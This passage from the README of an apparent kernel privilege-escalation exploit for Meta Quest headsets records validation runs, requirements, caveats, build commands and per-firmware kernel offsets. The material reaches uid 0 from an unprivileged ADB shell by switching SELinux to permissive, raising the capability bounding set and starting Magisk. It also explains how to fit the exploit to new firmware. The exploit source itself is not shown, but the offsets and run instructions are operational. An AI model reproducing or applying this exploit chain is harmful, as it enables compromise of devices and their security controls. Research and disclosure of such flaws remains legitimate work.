   bounding set; Q2/Quest Pro use the Phase 3 mask union). It writes the pre-created
   root-owned proof file, optionally runs Magisk post-ex, and restores SELinux.

## Validation

Environment: Quest 3 `eureka`, build `53145330044500520`, Android 14, kernel
`5.10.252-ge3ce31dc3774 #1 SMP PREEMPT`, security patch `2026-10-09`. Every run started with
`adb shell` uid 2000, `u:r:shell:s0`, SELinux Enforcing, no `adb root`, no `-k`, no `-u`, no
kprobes; the final Macaron runs began from a clean Enforcing boot and each non-Magisk run
left the device clean. The Magisk run was followed by a reboot. Logs are in
`docs/validation/`.

Historical logs recorded before the Macaron rename retain the old `q3lpe` / `finalN`
filenames; the final binary is `macaron`. The `macaron_*` rows below were recorded before
the Q2/Quest Pro Phase 3 change; the top row is the current release binary.

| Log | Mode | Phase 1 | Root | Result |
|---|---|---|---|---|
| `q3_53145330044500520_locked_capraise_magisk.log` | release `macaron`, default embedded target, `-M -a 20000` | attempt 312 (1.25 s) | attempt 986 (phase2 674, 3.94 s); cap raise 1254 | Locked-retail Q3 shell `CapBnd=0xc0`; Phase 3 union `0x7ffffffff`; Magisk policy reapplied, `magiskd` up, MagiskSU uid 2000/0, `su` uid 0 under Enforcing; no reboot |
| `q3_52433670048800520_default.log` | release `macaron`, new Quest 3 build `52433670048800520`, `-t <file>` | attempt 222 (0.80 s) | attempt 681 (phase2 459, 2.43 s) | AF_UNIX default; proof OK; SELinux restored with exact caps |
| `q3_52433670048800520_magisk.log` | release `macaron`, new Quest 3 build `52433670048800520`, `-t <file> -M` | attempt 498 (1.76 s) | attempt 1071 (phase2 573, 3.80 s) | Magisk policy load confirmed, `magiskd` up, manager installed, MagiskSU uid 2000/0, `su` uid 0 under Enforcing |
| `q3_final_capraise_regression.log` | release `macaron` (Phase 3 enabled only for 4.19), `-t <file>` | attempt 912 (3.71 s) | attempt 1767 (phase2 855, 7.18 s) | `cap_bset_raise=0`; AF_UNIX default; root proof OK; SELinux restored with exact caps |
| `macaron_default_afunix_q3.log` | final `macaron`, `-t <file>` (auto → AF_UNIX default) | attempt 390 (1.60 s) | attempt 743 (phase2 353, 3.05 s) | policy reload, Enforcing restored with exact caps, crash buffer empty, `macaron_root_proof` OK |
| `macaron_io_uring_override_q3.log` | final `macaron`, `--reclaim io_uring` (opt-in) | attempt 29 (0.12 s) | attempt 90 (0.38 s) | io_uring path still works when explicitly selected |
| `macaron_magisk_afunix_q3.log` | final `macaron`, `-t <dir> -M` (AF_UNIX default) | attempt 1029 (4.13 s) | attempt 1165 (4.68 s) | fresh Singularity Magisk startup, policy load confirmed, magiskd up, MagiskSU uid 2000/0, `su` uid 0 under Enforcing; clean after reboot |
| `macaron_default_q3.log` | pre-switch `macaron`, `-t <file>` (auto → io_uring) | attempt 409 (1.68 s) | attempt 620 (2.54 s) | policy reload, Enforcing restored with exact caps, crash buffer empty, `macaron_root_proof` OK |
| `macaron_afunix_q3.log` | pre-switch `macaron`, `--reclaim af_unix` | attempt 357 (1.44 s) | attempt 846 (3.43 s) | AF_UNIX stream order-3 reclaim works on 5.10 too; cleanup exact |
| `macaron_dir_4targets_q3.log` | pre-switch `macaron`, `-t <dir>` with all four target JSONs | attempt 141 (0.58 s) | attempt 212 (0.87 s) | auto-selected Quest 3 for build `53145330044500520`; cleanup/proof OK |
| `macaron_magisk_q3.log` | pre-switch `macaron`, `-t <dir> -M` | attempt 410 (1.68 s) | attempt 551 (2.28 s) | fresh Singularity Magisk startup, policy load confirmed, magiskd up, MagiskSU uid 2000/0, `su` uid 0 under Enforcing; clean after reboot |
| `final4_default_multitarget.log` | pre-rename binary (runtime-target aware), `-t <file>` | attempt 24 (0.10 s) | attempt 118 (0.50 s) | policy reload (1,345,275 B), Enforcing restored with exact caps, crash buffer empty, proof OK |
| `final4_dir_autoselect_4targets.log` | `-t <dir>` with all four target JSONs | attempt 983 (4.04 s) | attempt 1044 (4.30 s) | auto-selected Quest 3 target; cleanup/proof OK |
| `final4_magisk.log` | `-t <file> -M` | attempt 1841 (7.54 s) | attempt 2175 (8.92 s) | Magisk already active from prior run; policy re-read and Enforcing restored; `su` uid 0 under Enforcing; after reboot no `su` |
| `final3_default_clean_tree.log` | previous binary (pre-multi-target), `-t <file>`, clean boot | attempt 3636 (24.57 s) | attempt 3786 (25.23 s) | policy reload, Enforcing restored with exact caps, crash buffer empty, proof OK; clean boot after showed no `su` (Magisk tmpfs cleared) |
| `final2_default_run.log` | `-t <file>`, default cleanup | attempt 6129 (31.45 s) | attempt 7815 (38.23 s) | policy reload (1,327,777 B), Enforcing restored with exact caps, crash buffer empty, proof OK |
| `final2_magisk_run.log` | `-t <dir> -M` (directory auto-select) | attempt 1203 (4.76 s) | attempt 1326 (5.24 s) | Singularity rc=0, magiskd up, manager installed, MagiskSU granted, policy via `magiskpolicy --live`, Enforcing, `su` uid 0 under Enforcing, crash buffer empty |
| `cleanup4_selinux_reload.log` | dev cleanup test (no Magisk) | attempt 3054 | attempt 4931 | normal policy reload + `setenforce 1`, exact caps, crash buffer empty |
| `magisk_postex_test.log` | dev Magisk test | attempt 3866 | attempt 3974 | Magisk startup succeeded; manager installed later via `su`; `su` works under Enforcing |
| `kprobe_fake_path_trace.log` | dev trace | — | — | kprobe proof that the fake socket reaches `udp_lib_unhash` with `pprev=cred+56 next=cap_val ref=0x100` |

Quest 2 hardware validation (build `52322490019800150`, kernel
`4.19.325-cip132-st16-g01e3f6ad6993`) now covers both default mode and `-M`. With the final
tuned target, the default-mode run reached Phase 1 at attempt 2763 (spin 6125 ns) and ROOT
at attempt 10420 in 111.04 s, then reloaded the stock policy and restored Enforcing. The
final release build's `-M` validation run (`q2_52322490019800150_magisk_capraise.log`)
reached Phase 1 at attempt 120, ROOT at attempt 1519 (Phase 2 1399), accepted its Phase 3
mask on the first credential candidate, and raised `cap_bset` at attempt 1993 (Phase 3 474,
20.05 s total). The root child's capability status was `CapInh=00000000ffffffaa`,
`CapPrm=CapEff=ffffffaaffffffff`, `CapBnd=ffffffaad1fda955`; Magisk policy load was confirmed,
`magiskd` started, the manager was installed, MagiskSU was granted to uid 2000/0, SELinux
was restored to Enforcing, and `/debug_ramdisk/su -c 'id; getenforce'` returned uid 0 in
`u:r:magisk:s0` with `Enforcing`. The earlier pre-Phase-3 failure is retained as
`q2_52322490019800150_magisk_fail.log` for comparison. Earlier tuning logs:
`q2_52322490019800150_root.log`, `q2_52322490019800150_root_6200.log`,
`q2_52322490019800150_root_5bucket.log`, `q2_52322490019800150_uaf_probe.log`,
`q2_52322490019800150_t8000_sweep.log`, and `q2_52322490019800150_t2000_sweep.log`. See
`docs/VALIDATION.md`.

The original timing-cache validation (binary
`a633ef6c54876788b26e9e2abbf81d44271c48f24c52730a3734fe75f76a677b`) is recorded in
[`docs/VALIDATION.md`](docs/VALIDATION.md) section 6 and logs `q3_tuner_release.log`,
`q3_tuner_forced_fallback.log`, `q3_tuner_cached_longtimer.log`, and `q3_tuner_magisk.log`.
The performance/auto-planner work on the current branch is recorded in section 7 and logs
`q3_perf_cached_fast.log`, `q3_perf_ootb_fast.log`, and `q3_perf_phase2_fallback.log`.

The delivered `macaron` binary on this experimental branch was built from this tree with
`build.sh`; its SHA-256 is
`ce892cdf7f9e1575067eafbf2c475e0b423ebb3b07cdd80e2d608c93f134b426` (see `SHA256SUMS`).
This binary adds `--phase2-rotate` (default off), so default runtime behavior matches the
`093a029` binary (`db8d68fa...`) validated above.
The Quest 2/Pro targets were not run on the Quest 3; an explicit wrong-build target is
refused before the exploit executes. Performance validation for this branch was on the
primary Quest 3; 4.19 planner behavior is based on collaborator hardware logs and still needs
a final hardware pass of the release binary.

Reclaim benchmark (pre-switch `macaron`, Quest 3, 19 runs per mode):
[`docs/RECLAIM_BENCHMARK.md`](docs/RECLAIM_BENCHMARK.md). AF_UNIX was faster in this sample
(median root time 3.87 s vs 4.72 s) and completed 19/19 cleanly; io_uring had two device
reboots in 19 runs. The difference is not statistically conclusive at this sample size, but
it drove the default switch: `auto` now selects AF_UNIX on every target, while
`--reclaim io_uring` remains available for the 5.10 path.

## Requirements

- Meta Quest 3 on a build/kernel covered by a target JSON (hardware-validated:
  `53145330044500520` / `5.10.252-ge3ce31dc3774`, plus `52433670048800520` /
  `5.10.246-gd018cc32fc4f`). Factory-reset/relocked Quest 3/3S shells whose
  `CapBnd=0xc0` are handled by the runtime-gated Phase 3 capability raise. Quest 3S build `4183210031400610`
  is statically implemented (not hardware-tested). Quest 2 build `52322490019800150`
  is hardware-validated for both default root and `-M` Magisk post-ex with its tuned target
  (see `docs/VALIDATION.md`). Quest 2 build `52371960030000150` and Quest Pro
  (`51583910030000340`) are statically implemented with the AF_UNIX stream order-3 reclaim
  and have the same `cap_bset_raise` feature enabled in their target JSONs, but have not been
  run on hardware.
- Embedded target data for your firmware. If your build is not covered, generate a target
  JSON with `tools/gather_target.py` and rebuild (or pass it at runtime with `-t`).
- Normal ADB access as `shell` (uid 2000). No root, kprobes or writable system partition.
- All targets need `CONFIG_PREEMPT=y`, `CONFIG_UNIX`/SOCK_STREAM, order-3 UDP slabs, and
  `perf_event_paranoid=-1` for the default AF_UNIX path. 5.10 targets also need strict CFI,
  SLUB with `SLUB_CPU_PARTIAL`, and (only for the optional override) `CONFIG_IO_URING`.
  The 4.19 targets use the no-CFI direct `udp_lib_unhash` path. `perf_event_paranoid` and
  SELinux policy are runtime properties not visible in the boot image.

## Caveats

- The SELinux toggle makes the device **permissive** while the exploit runs. The default
  post-ex restores enforcing in memory; if the exploit fails before root, reboot to restore
  it. Root is required to write `/sys/fs/selinux/load` and `/sys/fs/selinux/enforce`.
- The timing cache is a hint, not part of the exploit geometry. Firmware updates, a different
  launch UID/CPU affinity mask, or a different thermal/frequency state can shift the winning
  timing; run `--tune` again after such changes. A sweep that reaches Phase 1 but exhausts
  `-a` before completing Phase 2/3 leaves SELinux permissive and needs a reboot. Use a large
  enough `-a` for tuning (the target defaults are 200000 for Quest 3/3S and 60000 for Quest 2).
- `-M` starts Magisk on tmpfs; **a reboot clears Magisk** (the manager app stays installed).
  The Magisk post-ex intentionally does not patch the boot image (fuguquest Singularity
  behaviour). `-R` and `-M` are mutually pointless together: `-R` reboots immediately and
  skips Magisk/cleanup.
- The exploit briefly toggles system SELinux state; Android's framework may be restarting
  services while Magisk starts. `postex.sh` waits for the package service and retries the
  manager install.
- Files created while SELinux is permissive can end up unlabeled after a reboot. The
  exploit pre-creates its proof and post-ex files **before** Phase 1 so they keep valid
  `shell_data_file` labels; it also cannot delete old unlabeled files from earlier
  development runs.
- Pointers addends and heap sizes in the target JSON must remain consistent with
  `modprobe_path` low bytes and the UDP slab order; the target loader validates these
  invariants and refuses inconsistent JSONs.
- A development run that wrote `security_hook_heads` (which is `__ro_after_init`) hung the
  device; the final exploit does not touch it.
- All targets now default to the AF_UNIX stream order-3 reclaim. Quest 2 build
  `52322490019800150` is hardware-validated with the tuned timer/spin target; Quest 2
  build `52371960030000150` and Quest Pro remain statically verified. Restricted shell
  capability state (`CapBnd=0xc0`, optionally with locked `SECURE_NOROOT`) is handled by
  Phase 3 on both 4.19 Q2/Pro and locked-retail 5.10 Quest 3/3S; full-cap units skip it.
  Phase 3 raises `cap_bset` and clears those securebits so the root child keeps its capability mask (validated with
  Magisk on Quest 2 build `52322490019800150` and locked-retail Quest 3 build
  `53145330044500520`; see `docs/VALIDATION.md`). The mask selector
  depends on runtime KASLR/slab pointer bits, retries up to 64 root-cred allocations, and
  reports any critical capability it could not cover. The Quest 3
  benchmark (19 runs per mode) had two device reboots on the opt-in io_uring path and none
  on AF_UNIX; io_uring remains available via `--reclaim io_uring`. The 4.19
  `selinux_state` layout is supported by the loader; see
  [docs/STATIC_VERIFICATION.md](docs/STATIC_VERIFICATION.md).

## Repository layout

| Path | Description |
|---|---|
| `macaron.c` / `macaron` | final exploit source / static aarch64 binary (post-ex assets and target JSON bundle embedded) |
| `build.sh` | WSL build script (NDK r27.3; regenerates `targets_gen.h` and embeds Magisk assets + target JSONs) |
| `build.ps1` | Windows/PowerShell equivalent build script (`-Ndk <ndk-root>`; same embedding) |
| `targets/` | embedded target JSONs (Quest 3 / 3S / XSE pack plus Quest 2 / Quest Pro) |
| `tools/embed_targets_macaron.py` | packs `targets/*.json` into `targets_gen.h` for the embedded auto-select bundle |
| `tools/gather_target.py` | boot image → target JSON gather tool |
| `postex/postex.sh` | Magisk post-ex driver (adapted from fuguquest) |
| `postex/assets/` | vendored Singularity Magisk APK + `singularity_magisk.sh`, MIT license, provenance README |
| `docs/VALIDATION.md`, `docs/validation/` | Quest 3 and Quest 2 build `52322490019800150` hardware validation summary and run logs |
| `docs/STATIC_VERIFICATION.md` | cross-model static verification (Quest 3S/2/Pro) and reclaim analysis |
| `docs/QUEST1_STATIC_CHECK.md` | bonus Quest 1 (4.4.205) static check — current chain not applicable |
| `docs/RECLAIM_BENCHMARK.md`, `docs/validation/macaron_bench/` | io_uring vs AF_UNIX benchmark and per-run logs |
| `docs/PROGRESS.md` | historical engineering log (chronological; earlier sections superseded by this README) |
| `SHA256SUMS` | checksums of the final binary and key assets |

## Build

```bash
bash /mnt/c/QuestLPE/cve-2026-98276_exploit/build.sh
```

requires the NDK at `/home/henry/q3cfw/toolchains/android-sdk/ndk/27.3.13750724` (override
with `NDK=`). It compiles `macaron.c` with `--target=aarch64-linux-android30 -static -O2
-pthread`, converts the post-ex assets with `llvm-objcopy -I binary -O
elf64-littleaarch64`, regenerates `targets_gen.h` from `targets/*.json`, and links `macaron`.
The target bundle is compiled in and auto-selected by `ro.build.version.incremental`; `-t`
overrides it at runtime. If `tools/embed_targets_macaron.py` or `targets/` is missing, the
build removes a stale `targets_gen.h` and produces a binary that requires `-t`. On Windows,
`build.ps1 -Ndk <ndk-root>` performs the same build.

## Key offsets (target `q3_53145330044500520`; all live in the target JSON)

| Symbol | Offset from `_text` |
|---|---|
| `_text` (static base) | `0xffffffc008000000` |
| `_ctype` (`x28` KASLR leak) | `0x1ee1d38` |
| `prepare_creds` allocation callsite | `0x20b370` |
| `sk_data_ready_target` (`udp_lib_unhash.cfi_jt`) | `0x143fb88` |
| `udp_prot` | `0x28475b8` |
| `init_net` | `0x284e840` |
| `selinux_state` | `0x29531d8` |
| `modprobe_path` | `0x2718790` |
| `kptr_restrict` | `0x26fa83c` |
| `struct cred` size / alloc | `0xa8` / `0xc0` (CAP_PERMITTED `0x30`, CAP_EFFECTIVE `0x38`) |
| `struct udp_sock` / fake slot | `0x4c0` (1216) |
| fake reclaim page | `0x8000` (32768) |

## Credits / license

- **Magisk** by topjohnwu and the Singularity fork authors (Magisk is GPLv3).
- Mochi — Quest 2 reference exploit (its tasklet chain does not
  work on Quest 3's CFI; the final chain here is different).
